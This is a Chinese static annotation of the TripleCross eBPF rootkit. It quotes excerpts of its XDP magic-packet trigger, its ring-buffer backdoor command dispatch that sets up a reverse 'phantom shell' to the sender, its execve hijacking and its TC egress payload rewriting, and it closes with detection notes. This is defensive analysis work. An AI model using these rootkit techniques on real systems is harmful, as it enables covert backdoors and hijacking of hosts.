# 05：TripleCross 的 XDP 触发器、ring buffer 命令与 execve 劫持注释

本文只做静态注释，绑定 `上游原文/triplecross/src/ebpf/` 下实际行号。代码块是上游原文节选（标题标出源行范围），`// ...` 表示删去的中间行；代码块外的段落是补写说明。完整原文见 [上游原文/triplecross/](../上游原文/README.md)。TripleCross 仓库为 GPL-3.0（`LICENSE`），BPF 源文件 `kit.bpf.c:44` 的 `license` 字符串为 "Dual BSD/GPL"。未编译、未加载。

TripleCross 是公开的 eBPF rootkit 完整实现（README 有架构与命令表）。选它作注释样本，是因为它把**数据面触发（XDP/TC）**、**内核侧事件回流（ring buffer）**、**进程执行劫持（execve）**与**目录枚举隐藏（getdents64）**放在一个项目里，补足了 bad-bpf（只有 syscall 出口改写）与 nysm（只有可见性隐藏）没覆盖的“网络触发”这一面。

## 1. XDP 程序入口：从网络包到内核态命令

原文摘录，`src/ebpf/kit.bpf.c:91-109`（节选）：

```c
SEC("xdp_prog")
int xdp_receive(struct xdp_md *ctx){
    void *data_end = (void *)(long)ctx->data_end;
    void *data = (void *)(long)ctx->data;

    unsigned int payload_size;
    struct ethhdr *eth = data;
    char *payload;
    struct tcphdr *tcp;
    struct iphdr *ip;

    //Bound checking the packet before operating with it
    //Otherwise the bpf verifier will complain
    if(ethernet_header_bound_check(eth, data_end)<0){
        bpf_printk("Bound check fail A");
        return XDP_PASS;
    }
```

注释：

- `SEC("xdp_prog")` 是 XDP（eXpress Data Path）程序：挂载在网卡入口的 XDP hook 上，`struct xdp_md` 的 `data`/`data_end` 是包缓冲区的起止。XDP 在驱动最早期执行，不需要分配 `sk_buff`，性能很高，也能直接读原始帧。
- 代码访问 `eth` 之前用 `ethernet_header_bound_check(eth, data_end)` 做边界检查，注释直白地说“不做验证器会报错”：**BPF 验证器要求每一次对包数据的访问都能证明在 `data_end` 以内**，边界检查是写 XDP 程序的硬性套路。检测视角看，一个 XDP 程序里若大量 `bpf_printk`（如 67、70、85 行）与边界检查，形态上很“开发调试版”，不是生产监控程序。
- XDP 是**数据面**挂点：它不经过 `sys_enter/sys_exit` 路径，与 `getdents64`/`bpf()` 那条线完全独立，能在网络栈之上直接对包做决定（`XDP_PASS`、`XDP_DROP`、`XDP_TX`、`XDP_REDIRECT`）。

原文摘录，`src/ebpf/kit.bpf.c:65-87`：

```c
static __always_inline int check_phantom_payload(char* payload, int payload_size, void* data_end, struct iphdr* ip, struct tcphdr* tcp){
    if (tcp_payload_bound_check(payload, payload_size, data_end)){
            bpf_printk("G");
            return XDP_PASS;
        }
    bpf_printk("Detected possible phantom shell command\n");
    //Check if phantom shell command
    char phantom_request[] = CC_PROT_PHANTOM_COMMAND_REQUEST;
    int is_phantom_request = 1;
    for(int ii=0; ii<sizeof(CC_PROT_PHANTOM_COMMAND_REQUEST)-1; ii++){
        if(phantom_request[ii] != payload[ii]){
            is_phantom_request = 0;
            break;
        }
    }
    if(is_phantom_request == 1){
        execute_key_command(CC_PROT_COMMAND_PHANTOM_SHELL, ip->saddr, tcp->source, payload, payload_size);
        return 1;
    }
    bpf_printk("Not phantom shell\n");
    return 0;
}
```

注释：

- 这里做的是**魔术字符串触发**：把 TCP payload 的前 `sizeof(CC_PROT_PHANTOM_COMMAND_REQUEST)-1` 字节与常量串比较（`constants.h` 定义），相同就调用 `execute_key_command`。这种“攻击者在任意一个包里塞固定前缀就激活功能”的方式不依赖监听端口、不需要握手，是 XDP 用作后门触发器的典型原因。
- 返回值 1 表示“已经处理这个包，XDP 管线应停止”，0 表示继续传递。注意调用 `execute_key_command` 之后并未改变包本身（仍可能 `XDP_PASS`），命令是“带外”送给内核事件通道的。
- handler 里 `bpf_printk` 很多：`bpf_printk` 会写入 `trace_pipe`/`trace_printk` 的 `bpf_trace_printk` 通道，是调试痕迹；防守侧在 `tracefs`/`dmesg` 中看到 eBPF 的 `Detected possible phantom shell command` 一类格式串，是可检索的线索（但这依赖程序用了 `bpf_printk`，rootkit 可以不用）。

原文摘录，`src/ebpf/include/xdp/backdoor.h:13-48`（节选）：

```c
static __always_inline int execute_key_command(int command_received, __u32 ip, __u16 port, char* optional_payload, int optional_payload_size){
    int pid = -1; //Received by network stack, just ignore
    switch(command_received){
        case CC_PROT_COMMAND_ENCRYPTED_SHELL:
            ring_buffer_send_backdoor_command(&rb_comm, pid, command_received, ip, port);
            break;
        case CC_PROT_COMMAND_HOOK_ACTIVATE_ALL:
            ring_buffer_send_backdoor_command(&rb_comm, pid, command_received, ip, port);
            break;
        case CC_PROT_COMMAND_HOOK_DEACTIVATE_ALL:
            ring_buffer_send_backdoor_command(&rb_comm, pid, command_received, ip, port);
            break;
        case CC_PROT_COMMAND_PHANTOM_SHELL:
            __u64 key = 1;
            struct backdoor_phantom_shell_data ps_new_data = {0};
            ps_new_data.active = 1;
            ps_new_data.d_ip  = ip;
            ps_new_data.d_port = port;
            if(optional_payload_size == 0){
                __builtin_memcpy(ps_new_data.payload, CC_PROT_PHANTOM_SHELL_INIT, 16);
            }else{
                __builtin_memcpy(ps_new_data.payload, optional_payload, optional_payload_size);
            }
            ring_buffer_send_request_update_phantom_shell(&rb_comm, pid, command_received, ps_new_data);
            break;
        default:
            bpf_printk("Command received unknown: %d\n", command_received);
    }
    return 0;
}
```

注释：

- XDP 上下文里没有“当前进程”（`bpf_get_current_pid_tgid()` 得到的是软中断/收包线程），所以 `pid = -1` 是作者注释里说的“Received by network stack, just ignore”。事件经 ring buffer（`rb_comm`）送给用户态 `kit.c`；用户态再按命令类型执行（`src/user/kit.c` 是分发点）。
- `CC_PROT_COMMAND_HOOK_ACTIVATE_ALL/DEACTIVATE_ALL` 这类命令让用户态去 enable/disable 各 hook，是完整 C2 化的控制面；`PHANTOM_SHELL` 命令把 `d_ip`/`d_port` 与初始 payload 放进 map，随后由 execve 路径生成对指定 `ip:port` 的反向 shell——**网络触发 + 内核事件通道 + 进程执行劫持**三步分离。
- `rings_buffer_send_*` 的实现（`include/data/ring_buffer.h`）就是把 struct 塞进 `rb_comm` 这个 `BPF_MAP_TYPE_RINGBUF`，与前面 01 注释里 `ringbuf.c` 的 reserve/commit 路径一致。ring buffer 是内核侧事件回流的共同机制，**合法观测框架与 rootkit 用的是同一个地图类型**。

## 2. execve 劫持：改写 filename 与 argv

原文摘录，`src/ebpf/include/bpf/exec.h:87-121`（节选）：

```c
static __always_inline int handle_tp_sys_enter_execve(struct sys_execve_enter_ctx *ctx, __u64 pid_tgid){
    //Check if the exec hijacker is active already
    char comm[TASK_COMM_LEN] = {0};
    int err = bpf_get_current_comm(comm, sizeof(comm));
    ...
    char* argv[NUMBER_ARGUMENTS_PARSED] = {0};
    char filename[ARGUMENT_LENGTH] = {0};
    if(ctx==NULL || ctx->argv == NULL){
        return -1;
    }
    if(bpf_probe_read_user(&argv, ARGUMENT_LENGTH, ctx->argv)<0){
        bpf_printk("Error reading 1\n");
    };
    if(bpf_probe_read_user(&filename, ARGUMENT_LENGTH, ctx->filename)<0){
        bpf_printk("Error reading 3\n");
    };
```

注释：

- `handle_tp_sys_enter_execve` 挂在 `sys_enter_execve` 的 tracepoint 上，参数 `ctx` 的 `filename`/`argv` 是用户态指针；113、119 行先用 `bpf_probe_read_user` 把原 filename 与 argv 数组读进栈上局部缓冲（`ARGUMENT_LENGTH`、`NUMBER_ARGUMENTS_PARSED` 为 `constants.h` 的常量）。读出来的 `filename` 后面用于“失败回滚”（205-207 行）。
- 93 行 `hijacker_state`/`EXEC_HIJACK_ACTIVE` 是开关，97-103 行还可按 `comm` 限定只劫持某个进程名（`TASK_COMM_NAME_RESTRICT_HIJACK`）——像攻击者的“只劫持 bash 的 exec”过滤器。

原文摘录，`src/ebpf/include/bpf/exec.h:136-163`（注释，节选）：

```c
/*
eBPF can only modify user memory, and thus we may find ourselves into trouble here
As it can be here https://elixir.bootlin.com/linux/v5.11/source/fs/exec.c#L2054
we receive an userspace buffer, which is later tweaked via getname().
Since we are hooking before that call, we should have user-accessible memory, however from my experience it works *only sometimes*.
...
However, there is no clear solution. bpf_probe_write_user is simply not reliable enough. Two problems arise:
1* The call simply fails and returns EFAULT(-14). This happens apparently randomly in some calls, but for some paths it ALWAYS happens,
   while others always work.
2* The call not only overwrites the filename, but also argv[0] with a single write. ...
*/
```

注释：

- 作者原注释（140-163 行）写明两个实测问题：`bpf_probe_write_user` 会返回 `EFAULT(-14)`，且有些路径总是失败；一次写入还会连带改到 `argv[0]`（用户态程序常把 filename 与 argv[0] 放在相邻缓冲区，相隔约 196 字节）。结论原话是 `bpf_probe_write_user is simply not reliable enough`（147 行）。这正对应 Linux 文档 `bpf.h:2602-2619` 的 TOC-TOU 警示（见 [01 注释](01-linux-bpf系统调用-ringbuf与写用户内存helper.md)）。
- 因此 39-85 行的 `test_write_user_unique` 先写 1 字节再回读、必要时回滚，用来探测“本次调用是否会被连带改写 argv[0]”；183 行写 `ctx->filename`（劫持路径），203 行把原 `filename` 写回 `argv[0]`。这些都是围绕“不可靠的写用户内存”打补丁。
- 同文件 `injection.h`（`syscall_injection_supported` 48 行、`check_syscall_opcodes` 60 行）是作者保留的另一条路径（系统调用注入）；在 `sys_enter_execve` 上改写用户态 filename 与 bad-bpf `exechijack.bpf.c:19-53` 同路，区别是 TripleCross 把它嵌进完整的命令/状态机，由 XDP 命令激活。

## 3. TC egress 与数据面回写

原文摘录，`src/ebpf/include/bpf/tc.c:23-24` 与 `:124-145`（节选）：

```c
SEC("classifier/egress")
int tc_egress(struct __sk_buff *skb) {
    ...
    bpf_skb_load_bytes(skb, ..., ...);
    ...
    bpf_skb_store_bytes(skb, ..., &csum, sizeof(csum), 0);
}
```

注释：

- `SEC("classifier/egress")` 是 TC（traffic control）classifier，挂在网卡的 egress 队列上，`struct __sk_buff` 有 `bpf_skb_load_bytes`/`bpf_skb_store_bytes` 这类读取、改写 `sk_buff` 的 helper。XDP 在收包侧、TC 在发包侧，二者合起来可以在内核里直接读写数据面内容。
- `exec.h:57/77/82/183` 与 `tc.c:124-145` 中多处 `bpf_skb_load_bytes`/`bpf_skb_store_bytes` 与校验和重算（csum）说明它在做 payload 级改写（发送出去的内容被修改）。这类“数据面改写”没有 syscall 痕迹，要靠 TC/XDP 程序枚举（`bpftool prog show type sched_cls/xdp`、`tc filter show`）才能发现。
- 在 `clsact` qdisc 上挂 TC filter 需要 `CAP_NET_ADMIN`（同 kprobe 需要 `CAP_PERFMON`），权限门槛仍是判断“谁能装”的依据之一（见 [01 注释](01-linux-bpf系统调用-ringbuf与写用户内存helper.md) 第 3 节）。

## 4. 与防守侧对照

- TripleCross 的每个挂点都是内核对外提供的合法接口：XDP、TC、tracepoint、kprobe、`bpf_probe_write_user`。它在架构上最接近一个“无用户态进程的代理”：命令从网络进，事件从 ring buffer 出，用户态 `kit.c` 只做命令执行与收尾。
- 检测上的含义：**只看 syscall 侧**（auditd、`sys_enter_*`、execve 事件）会漏掉 XDP/TC 的行为触发；**只看对象枚举**（`bpftool`）又会被 nysm 一类手法遮蔽。必须由内核配置（是否开启 BPF、是否允许非特权 XDP）、加载日志（`bpf_probe_write_user` 警告、`audit type=BPF op=LOAD`）、以及 XDP/TC 挂载点三条线交叉印证。
- 本文只读源码；TripleCross 的完整 README 与用户态部分在 `上游原文/triplecross/README.md`、`src/user/kit.c`，不在本文逐行注释范围。

文末出处：TripleCross，提交 `d825d4c8c0575ad1cc9e23beab8b2e466a385fab`，GPL-3.0；文件路径与行号相对 [上游原文/triplecross/](../上游原文/README.md)；取得日期 2026-12-20。未编译、未加载。
